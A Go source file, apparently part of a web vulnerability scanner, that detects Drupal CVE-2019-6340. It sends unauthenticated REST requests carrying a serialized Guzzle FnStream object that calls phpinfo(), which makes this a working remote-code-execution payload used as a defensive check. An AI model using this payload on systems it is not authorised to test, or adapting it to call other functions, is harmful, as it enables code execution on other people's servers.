package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DrupalREST{}) }

const ruleDrupalREST = "app.drupal.cve-2019-6340"

// drupalPHPInfo is phpinfo()'s heading, in its HTML output.
var drupalPHPInfo = []byte(`<h1 class="p">PHP Version `)

// DrupalREST checks Drupal 8 for CVE-2019-6340 (before 8.5.11 and 8.6.10):
// a link field's options, given in a REST request's body (hal_json),
// are unserialized as PHP before any permission check, so anyone builds
// objects whose destructors run code: Guzzle's FnStream calls the function
// its _fn_close names. Exploited widely. A site is exposed when it accepts
// REST writes (POST or PATCH) of any entity, with the HAL module.
//
// On Drupal, it posts /node?_format=hal_json, then patches /node/1, without
// credentials, a shortcut whose link options are a serialized FnStream
// that calls phpinfo() when destroyed: phpinfo's heading in the answer
// (absent from the answer to the same request without it) is the finding.
// phpinfo takes no arguments and changes nothing; the request is refused
// for want of permission afterwards, so nothing is created.
type DrupalREST struct{}

func (DrupalREST) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.drupal-rest",
		Name: "Drupal REST unserialize (CVE-2019-6340)",
		Description: "On Drupal, sends REST (POST and PATCH, hal_json) a link field whose options are a Guzzle FnStream calling " +
			"phpinfo() when destroyed: phpinfo's output means anyone runs code. Nothing is created.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "drupal", "php", "deserialization", "rce"},
		Rules:         []string{ruleDrupalREST},
	}
}

func (DrupalREST) Run(ctx context.Context, env *engine.Env) error {
	drupal := false
	for _, ex := range pages(env) {
		if strings.HasPrefix(ex.Response.Header.Get("X-Generator"), "Drupal") || drupalPage.Match(ex.Body) {
			drupal = true
			break
		}
	}
	if !drupal {
		return nil
	}
	origin := env.Target.Scheme + "://" + env.Target.Host
	body := func(options string) []byte {
		b, _ := json.Marshal(map[string]any{
			"link":   []any{map[string]string{"value": "link", "options": options}},
			"_links": map[string]any{"type": map[string]string{"href": origin + "/rest/type/shortcut/default"}},
		})
		return b
	}
	const fnStream = `O:24:"GuzzleHttp\Psr7\FnStream":1:{s:9:"_fn_close";s:7:"phpinfo";}`
	send := func(method, path string, b []byte) *httpx.Exchange {
		u := env.Target.ResolveReference(&url.URL{Path: path, RawQuery: "_format=hal_json"}).String()
		req, err := http.NewRequestWithContext(ctx, method, u, bytes.NewReader(b))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/hal+json")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	for _, r := range []struct{ method, path string }{{http.MethodPost, "/node"}, {http.MethodPatch, "/node/1"}} {
		if ctl := send(r.method, r.path, body("a:0:{}")); ctl == nil || bytes.Contains(ctl.Body, drupalPHPInfo) {
			continue
		}
		ex := send(r.method, r.path, body(fnStream))
		if ex == nil || !bytes.Contains(ex.Body, drupalPHPInfo) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = string(body(fnStream))
		ev.Highlight = string(drupalPHPInfo)
		ev.Data = map[string]string{"method": r.method, "shown": "REST unserialized a link field's options from the request " +
			"body before any permission check: the Guzzle FnStream they held called phpinfo() when destroyed (an empty array " +
			"in its place didn't)"}
		env.Emit(finding.Finding{RuleID: ruleDrupalREST, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: ex.Request.URL.String(), Method: r.method, Parameter: "link[0].options", ParameterIn: "body"},
			Evidence: ev})
		return nil
	}
	return nil
}
